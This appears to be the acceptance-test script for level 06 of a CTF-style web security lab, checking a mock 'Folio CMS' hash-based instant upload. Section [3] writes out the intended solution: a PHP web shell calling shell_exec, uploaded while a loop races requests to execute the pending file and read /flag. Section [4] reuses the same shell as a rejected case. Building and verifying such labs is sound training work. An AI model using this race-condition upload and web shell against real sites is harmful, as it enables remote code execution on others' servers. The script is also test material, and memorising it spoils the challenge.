#!/usr/bin/env bash
# 第 06 关验收：正常业务 / 预期解（真实竞争窗口）/ 反例 / 无剧透 / 重置
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 8086

echo "== 第 06 关 · Folio CMS 素材秒传 =="
lab_down; lab_up; lab_wait /healthz.php

printf '\n[1] 正常业务\n'
hash_png=$(sha256sum "$HERE/src/seed/hero-banner.png" | awk '{print $1}')
resp=$(curl -sS -F "hash=$hash_png" -F "name=hero-banner.png" -F "file=@$HERE/src/seed/hero-banner.png" "$BASE/instant.php" || true)
assert_contains "$resp" '"ok":true' "合法图片完成摘要校验并归档"
assert_contains "$resp" 'hero-banner.png' "返回归档后的文件名"
assert_contains "$(curl -sS "$BASE/index.php")" "hero-banner.png" "素材库列表出现该文件"
assert_contains "$(curl -sS "$BASE/uploads/hero-banner.png" -o /dev/null -w '%{content_type}')" "image/png" "归档文件可直接访问"

printf '\n[2] 秒传命中\n'
resp=$(curl -sS -F "hash=$hash_png" -F "name=hero-copy.png" -F "file=@$HERE/src/seed/hero-banner.png" "$BASE/instant.php" || true)
assert_contains "$resp" '"instant":true' "相同摘要第二次提交直接命中"
assert_contains "$resp" 'hero-banner.png' "命中返回已有文件而不是重复归档"

printf '\n[3] 预期解（落盘与校验之间的竞争窗口）\n'
cat > "$TMP/poc.php" <<'PHP'
<?php echo "RCE:" . shell_exec($_GET['c'] ?? 'id'); ?>
PHP
hash_poc=$(sha256sum "$TMP/poc.php" | awk '{print $1}')
curl -sS -F "hash=$hash_poc" -F "name=poc.php" -F "file=@$TMP/poc.php" "$BASE/instant.php" > "$TMP/poc-resp" &
uploader=$!
hit=''
for _ in $(seq 1 160); do
  hit=$(curl -sS "$BASE/uploads/pending/$hash_poc.php?c=cat%20/flag" 2>/dev/null || true)
  case "$hit" in *"$FLAG"*) break ;; esac
  sleep 0.02
done
wait "$uploader" || true
assert_contains "$hit" "$FLAG" "暂存文件在删除前被执行并读到 flag"
assert_contains "$(cat "$TMP/poc-resp")" '"ok":false' "服务端最终仍判定内容不合规"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/poc.php")" "404" "恶意文件没有被归档"

printf '\n[4] 反例\n'
cat > "$TMP/plain.php" <<'PHP'
<?php echo "RCE:" . shell_exec($_GET['c'] ?? 'id'); ?>
PHP
hash_plain=$(sha256sum "$TMP/plain.php" | awk '{print $1}')
resp=$(curl -sS -F "hash=$hash_plain" -F "name=plain.php" -F "file=@$TMP/plain.php" "$BASE/instant.php" || true)
assert_contains "$resp" '"ok":false' "非图片内容被拒绝"
assert_contains "$resp" '不是可识别的图片' "拒绝文案是产品级提示"
sleep 1
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/pending/$hash_plain.php")" "404" "拒绝后暂存文件已被清理"
assert_not_contains "$(curl -sS "$BASE/index.php")" "plain.php" "素材库没有出现被拒绝的文件"

printf '\n[5] 无剧透\n'
lab_spoiler / /index.php /_folio/assets/admin.js

printf '\n[6] 重置\n'
lab_reset; lab_wait /healthz.php
resp=$(curl -sS -F "hash=$hash_png" -F "name=again.png" -F "file=@$HERE/src/seed/logo-mark.png" "$BASE/instant.php" || true)
assert_contains "$resp" '"ok":true' "重置后正常上传路径仍然成立"

lab_finish
